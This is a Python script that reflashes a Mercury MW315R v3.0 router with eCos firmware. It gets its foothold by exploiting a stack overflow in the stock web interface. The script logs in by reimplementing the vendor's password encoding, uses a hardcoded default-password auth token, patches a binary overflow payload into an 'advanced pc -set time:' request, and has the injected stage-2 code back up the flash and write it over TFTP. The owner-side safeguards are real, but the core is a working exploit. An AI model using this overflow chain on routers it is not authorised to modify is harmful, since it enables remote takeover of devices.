#!/usr/bin/env python3
"""MW315R v3.0 stock -> eCos one-click flasher (8 MiB and 1 MiB layouts).

Two-stage stock Web exploit flow:
  1. Upload the stock Web overflow payload (advanced pc -set time:...).
     Stage 2 reads the SPI flash JEDEC ID and uploads the complete stock
     flash over TFTP (8 x 1 MiB for 8 MiB W25Q64BV, 1 x 1 MiB for 1 MiB
     GD25Q08B) as bk0.bin.. + bkdone.bin, then resets.
  2. The host validates the backup, builds the per-unit calibration image,
     writes a private backup and starts the second exploit pass; stage 2
     fetches the images over TFTP, erases/writes them with the stock
     low-level SPI routines, verifies every byte by readback, uploads
     fldone.bin and resets.

The original flash is always backed up and validated before any erase or
write. Release images are downloaded from GitHub Releases when not present
in the current directory or next to this tool; known release assets are
checked by size and SHA-256.

Requires a TFTP server on UDP port 69: run as root or let this script start a
temporary python:3-alpine container with --net=host.
"""
import argparse
import errno
import getpass
import hashlib
import http.client
import json
import os
import pathlib
import re
import shutil
import socket
import struct
import subprocess
import sys
import tempfile
import time
import urllib.error
import urllib.parse
import urllib.request

TOOLS = pathlib.Path(__file__).resolve().parent
PROJECT_ROOT = TOOLS.parent
PRIVATE_ROOT = PROJECT_ROOT.parent.parent

STAGE2_BACKUP = TOOLS / "s2_backup.bin"
STAGE2_FLASH = TOOLS / "s2_flash.bin"
STAGE2_FLASH_1M = TOOLS / "s2_flash_1m.bin"
STAGE1_PAYLOAD = TOOLS / "stage1_payload.bin"
TFTP_SERVER = TOOLS / "tftp_server.py"

RELEASE_TAG = "mw315r-20270101"
RELEASE_BASE = ("https://github.com/alkaid-ops/mt7628-ecos-repeater/"
                "releases/download/%s/" % RELEASE_TAG)
# Release assets: file name -> (size, sha256)
RELEASE_FILES = {
    "mw315r-chainloader-128k-20270101.img": (
        131136,
        "f856470ab5e9b8ab1110bf12999703ff6425228708dbd658efc429dce3686e1a"),
    "eCos_MW315R_3.6.49.img": (
        890192,
        "e788a6eac8088251205f1eb8ac574fcc29ed32d352a0f6c92c87ca662b5a6c23"),
    "eCos_MW315R-1M_3.6.49.img": (
        889976,
        "e821657980715088c0be5ea674f9aaa6f1dc1876c4987d81893852bc945f907c"),
}
DEFAULT_CHAINLOADER = "mw315r-chainloader-128k-20270101.img"
DEFAULT_FIRMWARE = "eCos_MW315R_3.6.49.img"
DEFAULT_FIRMWARE_1M = "eCos_MW315R-1M_3.6.49.img"

EXPECTED_BOOTIMG_SHA256 = (
    "ab064dcf27ab049938cd52ba2c0c813bcc4a11cb37557c7d982efd41c4eed4c6")
EXPECTED_FIRMWARE_SHA256 = (
    "bd03d2baf83bd7497cfd01c1c405185729a2a2718ea08fe9c1fe38fa17f05749")

# Fixed string from the stock Web's Quary.js orgAuthPwd().
QUARY_CHARSET = (
    "yLwVl0zKqws7LgKPRQ84Mdt708T1qQ3Ha7xv3H7NyU84p21BriUWBU43odz3iP4rBL3cD0"
    "2KZciXTysVXiV8ngg6vL48rPJyAUw0HurW20xqxv9aYb4M9wK1Ae0wlro510qXeU07kV57"
    "fQMc8L6aLgMLwygtc0F10a0Dg70TOoouyFhdysuRMO51yY5ZlOZZLEal1h0t9YQW0Ko7oB"
    "wmCAHoic4HYbUyVeU3sfQ1xtXcPcf1aT303wAQhv66qzW")
ORG_PWD_KEY = "RDpbLfCPsJZ7fiv"
DEFAULT_PWD_AUTH = "WaQ7xbhc9TefbwK"
PAYLOAD_IP_OFFSET = 0x4c
FORBIDDEN_PAYLOAD_BYTES = {0x00, 0x09, 0x20, 0x2d}


class FlashError(Exception):
    pass


def log(msg):
    print("[%s] %s" % (time.strftime("%H:%M:%S"), msg), flush=True)


def sha256(data):
    return hashlib.sha256(data).hexdigest()


def verify_release_asset(path, name):
    size, digest = RELEASE_FILES[name]
    data = path.read_bytes()
    if len(data) != size or sha256(data) != digest:
        raise FlashError(
            "%s does not match the release asset (size/SHA-256): %d bytes, "
            "sha256 %s" % (path, len(data), sha256(data)))


def resolve_asset(name, explicit=None):
    """Explicit path, existing cwd/project copy, or download from the release."""
    if explicit:
        p = pathlib.Path(explicit).expanduser()
        if not p.is_file():
            raise FlashError("image not found: %s" % p)
        return p
    for base in (pathlib.Path.cwd(), PROJECT_ROOT):
        p = base / name
        if p.is_file():
            verify_release_asset(p, name)
            return p
    dest = pathlib.Path.cwd() / name
    part = dest.with_name(dest.name + ".part")
    log("downloading %s from GitHub Releases" % name)
    try:
        req = urllib.request.Request(
            RELEASE_BASE + name,
            headers={"User-Agent": "mw315r-oneclick-flash"})
        with urllib.request.urlopen(req, timeout=60) as r, open(part, "wb") as f:
            shutil.copyfileobj(r, f)
        verify_release_asset(part, name)
        os.replace(part, dest)
        os.chmod(dest, 0o644)
        return dest
    except FlashError:
        try:
            part.unlink()
        except OSError:
            pass
        raise
    except Exception as e:
        try:
            part.unlink()
        except OSError:
            pass
        raise FlashError("failed to download %s: %s" % (name, e))


def security_encode(a, b, c):
    """Port of stock Quary.js securityEncode().  latin1 byte strings."""
    if isinstance(a, bytes):
        a = a.decode("latin1")
    d = []
    la, lb, lc = len(a), len(b), len(c)
    for i in range(max(la, lb)):
        k = l = 187
        if i >= la:
            l = ord(b[i])
        elif i >= lb:
            k = ord(a[i])
        else:
            k = ord(a[i])
            l = ord(b[i])
        d.append(c[(k ^ l) % lc])
    return "".join(d)


def org_auth_pwd(pwd):
    return security_encode(pwd, ORG_PWD_KEY, QUARY_CHARSET)


def http_request(host, method, path, body=None, timeout=4.0):
    conn = http.client.HTTPConnection(host, 80, timeout=timeout)
    headers = {"Connection": "close"}
    if body is not None:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    try:
        conn.request(method, path, body=body, headers=headers)
        resp = conn.getresponse()
        data = resp.read()
        return resp.status, data
    finally:
        try:
            conn.close()
        except OSError:
            pass


def detect_stock(host):
    try:
        st, body = http_request(host, "GET", "/", timeout=4.0)
    except Exception as e:
        raise FlashError("cannot reach stock Web http://%s/: %r" % (host, e))
    if b"MW315R" not in body or b"<html" not in body.lower():
        raise FlashError(
            "http://%s/ is not the MW315R stock Web UI (already running eCos?)" % host)


def get_challenge(host):
    try:
        st, body = http_request(host, "POST", "/?code=2&asyn=0", b"")
    except Exception as e:
        raise FlashError("cannot get stock Web challenge: %r" % (e,))
    lines = body.split(b"\r\n")
    if len(lines) < 5 or lines[0].strip() != b"00007":
        raise FlashError(
            "unexpected stock Web challenge response: HTTP %s %r" % (st, body[:80]))
    challenge = lines[3].decode("latin1")
    charset = lines[4].decode("latin1")
    if len(challenge) == 0 or len(charset) == 0:
        raise FlashError("empty stock Web challenge")
    return int(lines[1]), challenge, charset


def web_login(host, password):
    for attempt in range(2):
        state, challenge, charset = get_challenge(host)
        session = security_encode(challenge, org_auth_pwd(password), charset)
        path = "/?code=7&asyn=0&id=" + urllib.parse.quote(session, safe="")
        try:
            st, body = http_request(host, "POST", path, b"")
        except Exception as e:
            raise FlashError("stock Web login request failed: %r" % (e,))
        first = body.split(b"\r\n")[0]
        if first == b"00000":
            log("stock Web login OK")
            return session
        if state == 5 and attempt == 0:
            log("stock default-password state detected; setting Web password")
            encoded = org_auth_pwd(password)
            path = "/?code=10&asyn=0&auth=" + DEFAULT_PWD_AUTH
            st2, body2 = http_request(host, "POST", path,
                                      encoded.encode("latin1"))
            first2 = body2.split(b"\r\n")[0]
            if first2 != b"00000":
                raise FlashError(
                    "setting stock Web password failed: errno=%r" % (first2,))
            continue
        raise FlashError(
            "stock Web login failed (state=%d, errno=%r)" % (state, first))
    raise FlashError("stock Web login failed")


def wait_stock_web(host, timeout=30.0):
    deadline = time.time() + timeout
    last = None
    while time.time() < deadline:
        try:
            st, body = http_request(host, "POST", "/?code=2&asyn=0", b"",
                                    timeout=1.5)
            if st == 401 and body.startswith(b"00007\r\n"):
                return
            last = "HTTP %s %r" % (st, body[:40])
        except Exception as e:
            last = repr(e)
        time.sleep(0.4)
    raise FlashError("timed out waiting for stock Web to recover: %s" % (last,))


def wait_web_down(host, timeout=10.0):
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            http_request(host, "POST", "/?code=2&asyn=0", b"", timeout=1.0)
        except Exception:
            return True
        time.sleep(0.3)
    return False


def detect_server_ip(router_ip):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((router_ip, 80))
        return s.getsockname()[0]
    finally:
        s.close()


def build_stage1_payload(server_ip):
    try:
        ip_bytes = bytes(int(x) for x in server_ip.split("."))
    except Exception:
        raise FlashError("invalid server address: %r" % server_ip)
    if len(ip_bytes) != 4:
        raise FlashError("invalid IPv4 address: %r" % server_ip)
    payload = bytearray(STAGE1_PAYLOAD.read_bytes())
    if len(payload) != 222:
        raise FlashError("stage1_payload.bin has wrong length: %d" % len(payload))
    payload[PAYLOAD_IP_OFFSET:PAYLOAD_IP_OFFSET + 4] = ip_bytes
    bad = sorted({b for b in payload if b in FORBIDDEN_PAYLOAD_BYTES})
    if bad:
        raise FlashError(
            "server address %s makes the payload contain forbidden bytes %s; use another host address"
            % (server_ip, ",".join("0x%02x" % b for b in bad)))
    return bytes(payload)


def trigger_stage1(host, session, payload):
    body = b"advanced pc -set time:" + payload
    path = "/?code=0&asyn=0&id=" + urllib.parse.quote(session, safe="")
    log("sending stack overflow request; waiting for stage2")
    try:
        st, data = http_request(host, "POST", path, body, timeout=2.0)
        first = data.split(b"\r\n")[0]
        log("overflow request returned HTTP %s %r" % (st, first[:40]))
    except (TimeoutError, socket.timeout, OSError,
            http.client.HTTPException) as e:
        log("overflow request got no HTTP response (expected: stage2 takes over and resets the device)")


class TftpRunner:
    def __init__(self, workdir, ready_path, image="python:3-alpine"):
        self.workdir = str(workdir)
        self.ready_path = str(ready_path)
        self.image = image
        self.name = "mw315r-oneclick-%d-%d" % (os.getpid(), int(time.time()))
        self.proc = None
        self.log_path = os.path.join(self.workdir, ".tftp-stdout.log")
        self.mode = None

    def can_bind_direct(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            s.bind(("0.0.0.0", 69))
            return True
        except PermissionError:
            return False
        except OSError as e:
            if e.errno == errno.EADDRINUSE:
                raise FlashError("local UDP port 69 is already in use; stop the service using it first")
            raise
        finally:
            s.close()

    def start(self):
        if os.path.exists(self.ready_path):
            os.unlink(self.ready_path)
        if self.can_bind_direct():
            self.mode = "direct"
            lf = open(self.log_path, "ab")
            self._lf = lf
            self.proc = subprocess.Popen(
                [sys.executable, str(TFTP_SERVER), self.workdir,
                 self.ready_path],
                stdout=lf, stderr=subprocess.STDOUT, start_new_session=True)
        else:
            self.mode = "docker"
            r = subprocess.run(
                ["docker", "run", "-d", "--name", self.name, "--net=host",
                 "-v", self.workdir + ":/tftproot",
                 "-v", str(TFTP_SERVER) + ":/tftp_server.py:ro",
                 self.image, "python3", "/tftp_server.py", "/tftproot",
                 "/tftproot/" + os.path.basename(self.ready_path)],
                capture_output=True, text=True)
            if r.returncode != 0:
                raise FlashError("failed to start TFTP container: %s" % r.stderr.strip())
        deadline = time.time() + 10.0
        while time.time() < deadline:
            if os.path.exists(self.ready_path):
                return
            if self.mode == "direct" and self.proc.poll() is not None:
                break
            if self.mode == "docker":
                r = subprocess.run(
                    ["docker", "inspect", "-f", "{{.State.Running}}",
                     self.name], capture_output=True, text=True)
                if r.returncode != 0 or r.stdout.strip() != "true":
                    break
            time.sleep(0.1)
        logs = self.logs()
        self.stop()
        raise FlashError("TFTP server did not become ready: %s" % logs[-1500:])

    def logs(self):
        if self.mode == "docker":
            r = subprocess.run(["docker", "logs", self.name],
                               capture_output=True, text=True)
            return (r.stdout or "") + (r.stderr or "")
        try:
            return open(self.log_path, "r", errors="replace").read()
        except OSError:
            return ""

    def stop(self):
        if self.mode == "docker":
            subprocess.run(["docker", "rm", "-f", self.name],
                           stdout=subprocess.DEVNULL,
                           stderr=subprocess.DEVNULL)
        elif self.proc is not None:
            try:
                self.proc.terminate()
                self.proc.wait(timeout=3)
            except Exception:
                try:
                    self.proc.kill()
                except Exception:
                    pass
        if hasattr(self, "_lf"):
            try:
                self._lf.close()
            except Exception:
                pass
        self.proc = None


def wait_file(path, timeout, desc, tftp):
    deadline = time.time() + timeout
    while time.time() < deadline:
        if path.is_file() and path.stat().st_size > 0:
            return
        time.sleep(0.2)
    logs = tftp.logs()
    raise FlashError("timed out waiting for %s (%ds); TFTP log tail:\n%s"
                     % (desc, timeout, logs[-1500:]))


def remove_if_exists(path):
    try:
        os.unlink(path)
    except FileNotFoundError:
        pass


def put_work_file(path, data):
    remove_if_exists(path)
    with open(path, "wb") as f:
        f.write(data)
    os.chmod(path, 0o644)


def put_work_copy(path, src):
    remove_if_exists(path)
    shutil.copyfile(src, path)
    os.chmod(path, 0o644)


def parse_bkdone(bkdone):
    if len(bkdone) != 16:
        raise FlashError("stage2 backup status has wrong length: %d" % len(bkdone))
    magic, step, rc, total_len = struct.unpack("<4I", bkdone)
    if bkdone[:4] != b"BKOK":
        raise FlashError("stage2 backup status failed: %r step=%d rc=%d"
                         % (bkdone[:4], step, rc))
    return total_len


def validate_backup(full, bkdone):
    total_len = parse_bkdone(bkdone)
    if total_len == 0x800000:
        layout = "8m"
    elif total_len == 0x100000:
        layout = "1m"
    else:
        raise FlashError("unexpected stock flash size: %d bytes" % total_len)
    if len(full) != total_len:
        raise FlashError("backup length mismatch: %d != %d" % (len(full), total_len))
    if full[0xd000:0xd004] != b"IMG0":
        raise FlashError("backup validation failed: 0xd000 is not the stock IMG0 header")
    if full[0xfa000:0xfa00b] != b"SDMP-CONFIG":
        raise FlashError("backup validation failed: 0xfa000 is not SDMP-CONFIG")
    boot_sha = sha256(full[:0xd000])
    fw_sha = sha256(full[0xd000:0xfa000])
    if boot_sha != EXPECTED_BOOTIMG_SHA256:
        raise FlashError("backup validation failed: U-Boot region SHA-256 mismatch %s" % boot_sha)
    if fw_sha != EXPECTED_FIRMWARE_SHA256:
        raise FlashError("backup validation failed: stock firmware region SHA-256 mismatch %s" % fw_sha)
    lan_mac = full[0xfe000:0xfe006]
    if (len(lan_mac) != 6 or lan_mac == b"\x00" * 6 or
            lan_mac == b"\xff" * 6 or (lan_mac[0] & 1)):
        raise FlashError("backup validation failed: invalid PROFILE LAN MAC")
    radio = full[0xff000:0x100000]
    if radio[:4] in (b"\x00" * 4, b"\xff" * 4):
        raise FlashError("backup validation failed: RADIO sector is empty")
    return layout, boot_sha, fw_sha


def make_calibration(full, layout):
    if layout == "1m":
        cal = bytearray(full[0xff000:0x100000])  # 4096 bytes
    else:
        cal = bytearray(b"\xff" * 0x10000)
        cal[0:0x1000] = full[0xff000:0x100000]
    lan = bytearray(full[0xfe000:0xfe006])
    wifi = bytearray(lan)
    wifi[5] = (wifi[5] - 1) & 0xff
    wan = bytearray(lan)
    wan[5] = (wan[5] + 1) & 0xff
    cal[0x04:0x0a] = wifi
    cal[0x28:0x2e] = lan
    cal[0x2e:0x34] = wan
    return bytes(cal)


def write_private(path, data):
    with open(path, "wb") as f:
        f.write(data)
    os.chmod(path, 0o600)


def check_image(path, kind, layout=None):
    data = path.read_bytes()
    if len(data) < 64 or data[:4] != b"\x27\x05\x19\x56":
        raise FlashError("%s is not a valid uImage: %s" % (kind, path))
    if kind == "chainloader" and len(data) > 0x23000:
        raise FlashError("chainloader too large: %d" % len(data))
    if kind == "firmware":
        if len(data) > 0xE0000:
            raise FlashError("eCos firmware too large for the stage2 scratch buffer: %d"
                             % len(data))
        if layout is not None:
            name = data[32:64].split(b"\0")[0].decode("latin1")
            want = {"8m": "zxrouter-MW315R",
                    "1m": "zxrouter-MW315R-1M"}[layout]
            if name != want:
                raise FlashError(
                    "eCos firmware board/layout mismatch: image name %r, layout %s requires %r"
                    % (name, layout, want))
    return data


def main():
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--router", default="192.168.1.1",
                    help="stock router LAN address (default 192.168.1.1)")
    ap.add_argument("--server-ip", default=None,
                    help="host IP on the router LAN side (default: detect route source address)")
    ap.add_argument("--password", default=None,
                    help="stock Web admin password; also MW315R_STOCK_PASSWORD or interactive prompt")
    ap.add_argument("--backup-dir", default=None,
                    help="private stock backup directory (default: backup-mw315r-<time> beside the e-waste checkout)")
    ap.add_argument("--chainloader", default=None,
                    help="8 MiB layout chainloader (default: %s, downloaded from GitHub Releases if missing)"
                         % DEFAULT_CHAINLOADER)
    ap.add_argument("--firmware", default=None,
                    help="eCos firmware image (default: layout-specific release asset; downloaded if missing)")
    ap.add_argument("--flash-timeout", type=int, default=180)
    ap.add_argument("--docker-image", default="python:3-alpine")
    ap.add_argument("--yes", action="store_true", help="do not ask for confirmation")
    ap.add_argument("--keep-work", action="store_true")
    args = ap.parse_args()

    password = (args.password or os.environ.get("MW315R_STOCK_PASSWORD"))
    if not password:
        if not sys.stdin.isatty():
            raise FlashError("stock Web password required: --password or MW315R_STOCK_PASSWORD")
        password = getpass.getpass("stock Web admin password: ")
    if not password:
        raise FlashError("stock Web password cannot be empty")

    host = args.router
    detect_stock(host)
    server_ip = args.server_ip or detect_server_ip(host)
    log("stock Web reached at %s; host service address: %s" % (host, server_ip))

    for p in (STAGE2_BACKUP, STAGE2_FLASH, STAGE2_FLASH_1M,
              STAGE1_PAYLOAD, TFTP_SERVER):
        if not p.is_file():
            raise FlashError("missing tool file: %s" % p)

    session = web_login(host, password)
    payload = build_stage1_payload(server_ip)
    if not args.yes:
        if not sys.stdin.isatty():
            raise FlashError("use --yes for non-interactive mode")
        ans = input("The full stock flash will be backed up and validated before flashing eCos. Do not cut power. Continue? [y/N] ")
        if ans.strip().lower() not in ("y", "yes"):
            log("cancelled")
            return 1

    tmp_root = "/tmp/opencode" if os.path.isdir("/tmp/opencode") else None
    workdir = pathlib.Path(tempfile.mkdtemp(prefix="mw315r-oneclick-",
                                           dir=tmp_root))
    os.chmod(workdir, 0o700)
    ready_path = workdir / ".tftp_ready"
    tftp = TftpRunner(workdir, ready_path, args.docker_image)
    backup_dir = None
    try:
        tftp.start()
        log("TFTP server ready (%s mode), work directory %s"
            % (tftp.mode, workdir))

        # ---------------- Phase 1: full stock flash backup ----------------
        put_work_file(workdir / "s2.bin", STAGE2_BACKUP.read_bytes())
        for name in list(workdir.glob("bk*.bin")) + [
                workdir / "bkdone.bin", workdir / "bkid.bin"]:
            remove_if_exists(name)
        trigger_stage1(host, session, payload)
        wait_file(workdir / "bkdone.bin", 120, "stock backup status bkdone.bin",
                  tftp)
        bkdone = (workdir / "bkdone.bin").read_bytes()
        total_len = parse_bkdone(bkdone)
        if total_len == 0x800000:
            layout = "8m"
        elif total_len == 0x100000:
            layout = "1m"
        else:
            raise FlashError("unexpected stock flash size: %d bytes" % total_len)
        bk_chunks = []
        for i in range(total_len // 0x100000):
            p = workdir / ("bk%d.bin" % i)
            if not p.is_file() or p.stat().st_size != 0x100000:
                raise FlashError("backup chunk missing or wrong size: %s" % p.name)
            bk_chunks.append(p.read_bytes())
        full = b"".join(bk_chunks)
        layout2, boot_sha, fw_sha = validate_backup(full, bkdone)
        if layout2 != layout:
            raise FlashError("backup layout mismatch")
        cal = make_calibration(full, layout)
        id_path = workdir / "bkid.bin"
        if id_path.is_file() and id_path.stat().st_size >= 4:
            idv = struct.unpack("<I", id_path.read_bytes()[:4])[0]
            if idv != 0xFFFFFF:
                log("flash JEDEC ID %02x %02x %02x"
                    % ((idv >> 16) & 0xff, (idv >> 8) & 0xff, idv & 0xff))
        log("stock %s layout (%d bytes) backed up and validated, SHA-256 %s"
            % ("1 MiB" if layout == "1m" else "8 MiB", len(full),
               sha256(full)))

        # Save private backup before doing any flash write.
        if args.backup_dir:
            backup_dir = pathlib.Path(args.backup_dir)
        else:
            backup_dir = PRIVATE_ROOT / (
                "backup-mw315r-" + time.strftime("%Y%m%d-%H%M%S"))
        backup_dir.mkdir(mode=0o700, parents=False, exist_ok=False)
        os.chmod(backup_dir, 0o700)
        write_private(backup_dir / ("mw315r-full-%s.bin"
                                    % ("1mb" if layout == "1m" else "8mb")),
                      full)
        restore = full[0xd000:0x100000]
        write_private(backup_dir / "mw315r-stock-restore.bin", restore)
        write_private(backup_dir / "mw315r-calibration-standard.bin", cal)

        if layout == "8m":
            chainloader = resolve_asset(DEFAULT_CHAINLOADER, args.chainloader)
            firmware = resolve_asset(DEFAULT_FIRMWARE, args.firmware)
            chain_data = check_image(chainloader, "chainloader")
            firm_data = check_image(firmware, "firmware", layout)
        else:
            chainloader = None
            chain_data = None
            firmware = resolve_asset(DEFAULT_FIRMWARE_1M, args.firmware)
            firm_data = check_image(firmware, "firmware", layout)
        if chainloader is not None:
            log("chainloader: %s (%d B)"
                % (chainloader.name, len(chain_data)))
        log("firmware: %s (%d B)" % (firmware.name, len(firm_data)))

        partitions = {
            "bootimg": {"offset": "0x0", "length": 0xd000,
                        "sha256": boot_sha},
            "firmware": {"offset": "0xd000", "length": 0xed000,
                         "sha256": fw_sha},
            "config": {"offset": "0xfa000", "length": 0x2000,
                       "sha256": sha256(full[0xfa000:0xfc000])},
            "explog": {"offset": "0xfc000", "length": 0x2000,
                       "sha256": sha256(full[0xfc000:0xfe000])},
            "profile": {"offset": "0xfe000", "length": 0x1000,
                        "sha256": sha256(full[0xfe000:0xff000])},
            "radio": {"offset": "0xff000", "length": 0x1000,
                      "sha256": sha256(full[0xff000:0x100000])},
        }
        if layout == "8m":
            partitions["unused_1m_4m"] = {
                "offset": "0x100000", "length": 0x300000,
                "sha256": sha256(full[0x100000:0x400000])}
            partitions["pattern_4m_8m"] = {
                "offset": "0x400000", "length": 0x400000,
                "sha256": sha256(full[0x400000:0x800000])}
        manifest = {
            "device": "Mercury MW315R v3.0",
            "layout": layout,
            "backup_time": time.strftime("%Y-%m-%d %H:%M:%S"),
            "method": "stock Web exploit stage2 TFTP PUT %dx1MiB"
                      % (total_len // 0x100000),
            "full_sha256": sha256(full),
            "calibration_sha256": sha256(cal),
            "stock_restore_sha256": sha256(restore),
            "partitions": partitions,
            "flashed_firmware": {
                "path": str(firmware), "size": len(firm_data),
                "sha256": sha256(firm_data)},
        }
        if chainloader is not None:
            manifest["flashed_chainloader"] = {
                "path": str(chainloader), "size": len(chain_data),
                "sha256": sha256(chain_data)}
        write_private(backup_dir / "manifest.json",
                      json.dumps(manifest, indent=2, ensure_ascii=False).encode())
        log("private backup saved: %s (mode 700)" % backup_dir)

        # Wait for the stock firmware to reboot and Web come back.
        time.sleep(1.0)
        wait_web_down(host, 8.0)
        wait_stock_web(host, 30.0)
        session = web_login(host, password)
        log("stock system rebooted and logged in again")

        # ---------------- Phase 2: flash calibration + eCos ---------
        if layout == "8m":
            put_work_file(workdir / "s2.bin", STAGE2_FLASH.read_bytes())
            put_work_file(workdir / "k.bin", chain_data)
        else:
            put_work_file(workdir / "s2.bin", STAGE2_FLASH_1M.read_bytes())
            remove_if_exists(workdir / "k.bin")
        put_work_file(workdir / "c.bin", cal)
        put_work_file(workdir / "f.bin", firm_data)
        remove_if_exists(workdir / "fldone.bin")
        trigger_stage1(host, session, payload)
        wait_file(workdir / "fldone.bin", args.flash_timeout,
                  "flash completion status fldone.bin", tftp)
        status = (workdir / "fldone.bin").read_bytes()
        if len(status) != 16:
            raise FlashError("fldone.bin has wrong length: %d" % len(status))
        magic, step, rc, length = struct.unpack("<4I", status)
        if status[:4] != b"FLOK" or step != 0 or rc != 0:
            raise FlashError(
                "stage2 flash failed: status=%r step=%d rc=%d len=%d"
                % (status[:4], step, rc, length))
        if length != len(firm_data):
            raise FlashError("stage2 firmware length mismatch: %d != %d"
                             % (length, len(firm_data)))
        if layout == "8m":
            log("chainloader/calibration/eCos written and verified byte-for-byte by the device")
        else:
            log("1 MiB calibration/eCos written to 0xFA000/0xD000 and verified by readback")
        log("device is resetting into eCos; rescue address 192.168.11.1 when no upstream DHCP lease")
        log("one-shot flash complete; stock backup kept in %s" % backup_dir)
        return 0
    finally:
        tftp.stop()
        if args.keep_work:
            log("temporary directory kept: %s" % workdir)
        else:
            shutil.rmtree(workdir, ignore_errors=True)


if __name__ == "__main__":
    try:
        sys.exit(main())
    except FlashError as e:
        log("error: %s" % e)
        sys.exit(1)
    except KeyboardInterrupt:
        log("interrupted")
        sys.exit(130)
